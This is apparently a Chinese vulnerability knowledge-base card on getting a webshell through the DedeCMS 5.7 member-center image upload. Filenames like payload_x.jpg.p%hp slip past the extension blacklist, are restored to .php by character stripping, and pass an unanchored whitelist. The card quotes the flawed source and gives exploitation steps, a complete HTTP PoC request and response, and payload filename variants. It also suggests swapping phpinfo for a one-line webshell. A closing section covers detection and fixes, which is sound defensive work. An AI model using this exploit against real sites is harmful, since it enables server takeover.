---
id: web-generic-file-upload-dedecms-select-images-post-split-php-suffix-gd-horse
title: DedeCMS 5.7 会员中心 select_images_post.php 上传：文件名用 %/?/* 拆开 php 后缀（payload_x.jpg.p%hp）躲过 uploadsafe 黑名单，过滤还原成 .php 后通过未锚定白名单，配 GD 重编码存活图片马 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: dedecms-select-images-post-char-split-php-suffix-filter-order-whitelist-bypass
tags:
- dedecms
- php
- file-upload
- blacklist-bypass
- character-stripping
- extension-bypass
- image-shell
- gd-reencode
- webshell
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1481
  verified_at: '2026-12-21T16:54:45+08:00'
  notes: 已对照原文与 25 张截图核对：uploadsafe 黑名单正则与 DEDEADMIN 判断、select_images_post 第 36 行字符剥离与第 37 行未锚定白名单、explode 取最后一段落盘、GD 重编码与 CKEditor 回显均与源码截图一致；重放 payload_x.jpg.p%hp / payload_x.jpg?.ph%p 及 var_dump 结果一致；与既有双扩展卡的差异（会员上下文需拆字符绕黑名单 + GD 存活图片马）成立
affected_versions: DedeCMS V5.7（原文：织梦 5.7 会员中心，测试包 V5.7-UTF8-SP2；原文称低于 5.7 亦可）
url: /docs/web/generic/file-upload/web-generic-file-upload-dedecms-select-images-post-split-php-suffix-gd-horse/
draft: false
kb_aliases:
- DedeCMS 5.7 会员中心图片上传 getshell
- select_images_post.php 上传图片马
- payload_x.jpg.p%hp
- payload_x.jpg?.ph%p
- payload_x.jpg.p*hp
- uploadsafe.inc.php 黑名单绕过
- DedeCMS 图片马 jpg_payload.php
- GD 重编码存活图片马
- 特殊字符拆开后缀绕过黑名单
- 织梦 5.7 SP2 前台 getshell
- 未锚定扩展名白名单校验
---

## 一句话结论

DedeCMS 5.7（原文测试包 V5.7 UTF8 SP2）会员中心发文编辑器的图片上传 `include/dialog/select_images_post.php`：全局上传检查 `include/uploadsafe.inc.php` 的扩展名黑名单 `php|pl|cgi|asp|aspx|jsp|php3|shtm|shtml` 只对**原始文件名**做非锚定子串匹配（出现 `.php` 就连中、会员上下文 `DEDEADMIN` 未定义时 `exit`），而 `select_images_post.php` 随后用 `preg_replace('#[ \r\n\t\*\%\\\/\?<>\\:\*\|":]{1,}#', '', $imgfile_name)` 把文件名里的 `% ? * < > / \ : | "` 等字符**全部剥掉**，再用未锚定的 `preg_match("#\.(".$cfg_imgtype.")#i", $imgfile_name)` 只问“文件名里是否出现过图片后缀”。把上传文件名写成 `payload_x.jpg.p%hp`（或 `payload_x.jpg?.ph%p`）：黑名单看不到连续的 `.php`，过滤后还原成 `payload_x.jpg.php` 并命中 `.jpg`，最后 `explode('.', $imgfile_name)` 只取**最后一段**当落盘后缀 → `uploads/allimg/<日期>/<uid>-<时间随机>.php`。配合能在 GD 重编码（`WaterImg`/`ImageResize`）后仍保留 PHP 代码的图片马（`php jpg_payload.php x.jpg` 生成）即可 getshell。

## 原理

- **入口链**：`select_images_post.php` 第 11-12 行 `require_once(dirname(__FILE__)."/config.php"); require_once(dirname(__FILE__)."/../../image.func.php");`
  - `include/dialog/config.php`：`require_once(dirname(__FILE__)."/../common.inc.php"); require_once(dirname(__FILE__)."/../userlogin.class.php");` 之后 `$cuserLogin = new userLogin(); if($cuserLogin->getUserID() <=0)` 时 `ShowMsg("<b>提示：需输入后台管理目录才能登录</b>...")` 并 `exit()`。即会员中心里必须**已登录**（`getUserID()>0`）才能走到上传；原文因此先让管理员在后台「系统→系统基本参数→会员设置」开启会员功能、注册会员并在后台把其“资料状况”改为正常使用状态。
  - `include/common.inc.php` 中 `if($_FILES){ require_once(DEDEINC.'/uploadsafe.inc.php'); }`：任何带文件的请求都会先跑 uploadsafe 的全局检查。
- **第一关 uploadsafe.inc.php：黑名单只看字面 `.php`**
  ```php
  $cfg_not_allowall = "php|pl|cgi|asp|aspx|jsp|php3|shtm|shtml";
  $keyarr = array('name', 'type', 'tmp_name', 'size');
  if ($GLOBALS['cfg_html_editor']=='ckeditor' && isset($_FILES['upload']))
  {
      $_FILES['imgfile'] = $_FILES['upload'];     // CKEditor 的 upload 字段改名成 imgfile
      $CKUpload = TRUE;
      unset($_FILES['upload']);
  }
  ...
  $$key = $_FILES[$key]['tmp_name'];
  ${$key.'_name'} = $_FILES[$key]['name'];
  ${$key.'_type'} = $_FILES[$key]['type'] = preg_replace('#[^0-9a-z\./]#i', '', $_FILES[$key]['type']);
  ${$key.'_size'} = $_FILES[$key]['size'] = preg_replace('#[^0-9]#','', $_FILES[$key]['size']);
  if(!empty(${$key.'_name'}) && (preg_match("#\.(".$cfg_not_allowall.")#i",${$key.'_name'}) || !preg_match("#\.#", ${$key.'_name'})) )
  {
      if(!defined('DEDEADMIN'))
      {
          exit('Not Admin Upload filetype not allow !');
      }
  }
  ```
  - 正则**没有锚定**，但要求字面连续的 `.php`。原始文件名 `payload_x.jpg.p%hp` / `payload_x.jpg?.ph%p` 里没有 `.php` 子串 → 黑名单不命中，会员上下文也能过。
  - 反过来，`1.jpg.php` 这种普通双扩展在会员中心会被这条 `exit('Not Admin Upload filetype not allow !')` 拦下（只有 `DEDEADMIN` 已定义的后台管理上下文才放行）。
  - 类型为图片时还要过 `getimagesize()`：
  ```php
  $imtypes = array("image/pjpeg", "image/jpeg", "image/gif", "image/png",
                   "image/xpng", "image/wbmp", "image/bmp");
  if(in_array(strtolower(trim(${$key.'_type'})), $imtypes))
  {
      $image_dd = @getimagesize($$key);
      if (!is_array($image_dd))
      {
          exit('Upload filetype not allow !');
      }
  }
  ```
  `Content-Type` 必须是上述图片类型（`image/jpeg` 即可），且上传内容必须是 `getimagesize()` 认得的真图片——这就是必须做“图片马”的原因：图片头过 `getimagesize`，PHP 代码藏在图片数据里。
- **第二关 select_images_post.php：先剥字符再“包含即过”的白名单**
  ```php
  $CKEditorFuncNum = (isset($CKEditorFuncNum))? $CKEditorFuncNum : 1;
  $imgfile_name = trim(preg_replace('#[ \r\n\t\*\%\\\/\?<>\\:\*\|":]{1,}#', '', $imgfile_name));
  if(!preg_match("#\.(".$cfg_imgtype.")#i", $imgfile_name))
  {
      ShowMsg("你所上传的图片类型不在许可列表，请更改系统对扩展名限定的配置！", "-1");
      exit();
  }
  ```
  - 第 36 行把 `% ? * < > / \ : | "` 空格与 `\r\n\t` 从**文件名**里删除；`payload_x.jpg.p%hp` → `payload_x.jpg.php`，`payload_x.jpg?.ph%p` → `payload_x.jpg.php`。
  - 第 37 行 `preg_match("#\.(".$cfg_imgtype.")#i", $imgfile_name)` 没有 `$` 锚定，只要求文件名**任意位置**含 `.jpg/.gif/.png/...`——`payload_x.jpg.php` 里的 `.jpg` 命中，通过。
  - 接着 `$sparr = Array("image/pjpeg", "image/jpeg", "image/gif", "image/png", "image/xpng", "image/wbmp"); $imgfile_type = strtolower(trim($imgfile_type)); if(!in_array($imgfile_type, $sparr)) ShowMsg("上传的图片格式错误...")`——抓包把 `Content-Type` 保持 `image/jpeg` 即可。
- **落盘后缀只取原文件名最后一段**
  ```php
  $filename_name = $cuserLogin->getUserID().'-'.dd2char(MyDate("ymdHis", $nowtime).mt_rand(100,999));//生成文件名称（此时还没有后缀）
  $filename = $mdir.'/'.$filename_name;
  $fs = explode('.', $imgfile_name);            // "payload_x.jpg.php" -> ["payload_x","jpg","php"]
  $filename = $filename.'.'.$fs[count($fs)-1];  // 取最后一段 .php
  $filename_name = $filename_name.'.'.$fs[count($fs)-1];
  $fullfilename = $cfg_basedir.$activepath."/".$filename;   // uploads/allimg/<yymmdd>/<uid>-<His+rand>.php
  move_uploaded_file($imgfile, $fullfilename) or die("上传文件到 $fullfilename 失败！");
  ```
  不管中间有几段扩展名，落盘名只看 `$fs[count($fs)-1]`——过滤后的 `payload_x.jpg.php` 最后一段是 `php`，所以文件名生成规则 `uid-时间+随机` 后直接拼 `.php`（目录按 `MyDate($cfg_addon_savetype,$nowtime)` 生成如 `170924`）。
- **落盘后的 GD 重编码——为什么必须“GD 存活图片马”**
  ```php
  if($resize==1)
  {
      if(in_array($imgfile_type, $cfg_photo_typenames)) { ImageResize($fullfilename, $iwidth, $iheight); }
  }
  else
  {
      if(in_array($imgfile_type, $cfg_photo_typenames)) { WaterImg($fullfilename, 'up'); }
  }
  ```
  文件落地后还会被 GD 库重新渲染（缩放 or 加水印），普通的 `copy 1.jpg/b + shell.php/a` 尾巴会被重编码丢掉或让代码错位失效；原文因此用能在 PHP-GD 处理后仍保留 webshell 的图片马：
  - 先上传一张正常 jpg，把服务器 GD 处理完的返回图下载下来（`x.jpg`）；
  - 执行 `php jpg_payload.php x.jpg` 生成 `payload_x.jpg`（基于 PHP-GD 处理算法的注入工具；原文提到两种思路：对比两张经 GD 转换的 gif 找不被改动区域注入代码，或利用 GD 算法问题）；
  - 提示：图片大一点成功率更高、shell 语句越短越好、不行就换图。
- **回显**：入库 `#@__uploads` 后，CKEditor 分支 `if ($GLOBALS['cfg_html_editor']=='ckeditor' && $CKUpload)` 输出
  `<script type="text/javascript">window.parent.CKEDITOR.tools.callFunction($CKEditorFuncNum, '$fileurl', '')</script>`，`$fileurl = $activepath.'/'.$filename` 直接是 `.php` 地址。
- **原文的调试验证**：在 `select_images_post.php` 第 37 行插 `var_dump($imgfile_name);exit();`，重放 `payload_x.jpg?.ph%p` 的请求返回 `string(17) "payload_x.jpg.php"`，证明字符过滤会把拆开的后缀还原。

## 触发条件

- DedeCMS 5.7 站点在后台「系统→系统基本参数→会员设置」开启会员功能，并审核/把注册会员的“资料状况”设为正常使用状态（会员才能发文章、用编辑器图片上传对话框）。
- 会员中心会话已登录（`userLogin->getUserID()>0`）；未登录会被 `include/dialog/config.php` 的 `ShowMsg("提示：需输入后台管理目录才能登录")` 拦掉。
- 编辑器为 CKEditor（`$cfg_html_editor=='ckeditor'`，上传字段名为 `upload`），走 `$CKUpload` 分支回显地址。
- `uploads/allimg/` 在 Web 可访问路径下且 `.php` 会被 Web 服务器解析（Apache+PHP 常见）。
- 上传需带合法图片 Content-Type 和真实图片内容（`getimagesize`），且图片会被 GD（WaterImg/ImageResize）重处理 → 用 GD 存活图片马。

## 利用步骤

1. 后台开启会员功能，注册一个会员账号，后台把其“资料状况”改成正常使用状态；以该会员登录。
2. 会员中心「发表普通文章」(`member/article_add.php`) → 编辑器点图片按钮 → 「上传」页签 → 选一张正常 jpg → 「上传到服务器上」。
3. Burp 抓包，确认请求：`POST /.../include/dialog/select_images_post.php?CKEditor=body&CKEditorFuncNum=2&langCode=zh-cn`，multipart 字段 `name="upload"`、`Content-Type: image/jpeg`；响应
   `<script>window.parent.CKEDITOR.tools.callFunction(2, '/.../uploads/allimg/<日期>/1-<...>.jpg', '');</script>`。
4. 右键保存该服务器处理后的 jpg 为 `x.jpg`；本地执行 `php jpg_payload.php x.jpg`，生成 `payload_x.jpg`（GD 重编码后仍保留 PHP 代码）。
5. 在 Burp 里把 `filename` 从 `payload_x.jpg` 改成 `payload_x.jpg.p%hp`（或 `payload_x.jpg?.ph%p` / `payload_x.jpg.p*hp`），`Content-Type` 保持 `image/jpeg`，重放。
6. 响应 script 中路径变成 `.../uploads/allimg/<日期>/1-<...>.php`；浏览器访问该 URL，图片马里的 `<?php phpinfo();` 被执行。

## PoC

```http
POST /DedeCMS-V5.7-UTF8-SP2/uploads/include/dialog/select_images_post.php?CKEditor=body&CKEditorFuncNum=2&langCode=zh-cn HTTP/1.1
Host: target
Cookie: PHPSESSID=<会员会话>; DedeUserID=<会员uid>; DedeUserID__ckMd5=<...>; DedeLoginTime=<...>; DedeLoginTime__ckMd5=<...>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryAOBqHeMxXBaUMlCf

------WebKitFormBoundaryAOBqHeMxXBaUMlCf
Content-Disposition: form-data; name="upload"; filename="payload_x.jpg.p%hp"
Content-Type: image/jpeg

<GD 存活图片马 payload_x.jpg 的二进制：真实 JPEG，内含短小的 <?php ... ?> 语句>
------WebKitFormBoundaryAOBqHeMxXBaUMlCf--
```

响应（原文）：

```html
<script type="text/javascript">window.parent.CKEDITOR.tools.callFunction(2, '/DedeCMS-V5.7-UTF8-SP2/uploads/uploads/allimg/170924/1-1F924220150930.php', '');</script>
```

访问 `/DedeCMS-V5.7-UTF8-SP2/uploads/uploads/allimg/170924/1-1F924220150930.php` 即返回 phpinfo 页面（原文验证）；换成一句话/管理型 webshell 即可控。

调试变体：`select_images_post.php` 第 37 行前插 `var_dump($imgfile_name);exit();`，以 `filename="payload_x.jpg?.ph%p"` 重放，响应 `string(17) "payload_x.jpg.php"`。

## 变体与关联

- 同端点、同一条未锚定白名单正则：[[web-generic-file-upload-dedecms-select-images-post-double-extension]]（那篇在 CKEditor 对话框上下文直接 `1.jpg.php` 落地；本卡是会员中心 `DEDEADMIN` 未定义、`1.jpg.php` 会被 uploadsafe 黑名单拦下的场景，必须拆字符绕黑名单 + GD 图片马）。
- 同 CMS 思路相近：[[web-generic-file-upload-dedecms-album-add-zip-double-extension]]（后台图集 ZIP 上传 GetMatchFiles 正则只看是否含 `.jpg`，`1.jpg.php` 解压落地）。
- 拆字变体：清洗字符类 `[ \r\n\t\*\%\\\/\?<>\\:\*\|":]` 里的任意字符放在 `php` 中间都行——`payload_x.jpg.p%hp`、`payload_x.jpg.ph%p`、`payload_x.jpg.p*hp`、`payload_x.jpg.ph>p`、`payload_x.jpg.p|hp` 等；也可在 `.jpg` 后插 `?`（`payload_x.jpg?.php`→过滤后 `.jpg.php`…）但必须在 `php` 内部插字符才躲得开黑名单。不要用不在字符类里的字符（如 `_`、`-`），过滤不会剥掉。
- 原样 `payload_x.jpg.php` 不可行：uploadsafe 的 `preg_match("#\.(php|...)#i")` 命中 `.php` 且在会员上下文 `DEDEADMIN` 未定义时直接 `exit('Not Admin Upload filetype not allow !')`。
- 若上传的 Content-Type 不在 `$cfg_photo_typenames` 内，`WaterImg/ImageResize` 不会调用，GD 重编码问题不存在——但 Content-Type 仍须在 `$sparr` 的图片白名单里才能过 `select_images_post.php` 的格式检查。
- 边界：会员功能未开启/会员未审核通过 → 进不了发文编辑器；上传目录禁止执行 `.php`、或服务端把落盘后缀强制成固定图片后缀则失效；图片过不了 `getimagesize` 会 `exit('Upload filetype not allow !')`。

## 检测与防御

- 修复：`uploadsafe.inc.php` 在匹配黑名单前先做和业务一致的规范化（或直接对 `pathinfo($name, PATHINFO_EXTENSION)` 取最终一段做白名单），并拒绝含多扩展名/特殊字符的文件名；`select_images_post.php` 的白名单正则加 `$` 锚定（`#\.(jpg|jpeg|png|gif|bmp)$#i`）；落盘名扩展名由服务端按图片类型固定映射，不要用 `explode('.')` 取上传文件名最后一段；上传目录禁脚本解析（Apache `php_admin_flag engine off`/RemoveHandler，Nginx 不转 PHP-FPM）。
- 检测：`select_images_post.php` 请求的 `filename` 含 `% ? * < > | :` 等夹在扩展名中的字符（如 `.p%hp`、`.ph%p`、`.p*hp`）；响应回显 `/uploads/allimg/.../*.php`；`uploads/allimg/<日期>/` 下出现 `.php` 文件；会员中心上传接口对同一会话高频重放图片上传。
- 审计线索：全局搜 `select_images_post`/`uploadsafe`，对比“先删字符再匹配”的过滤顺序与黑名单是否作用于原始名。
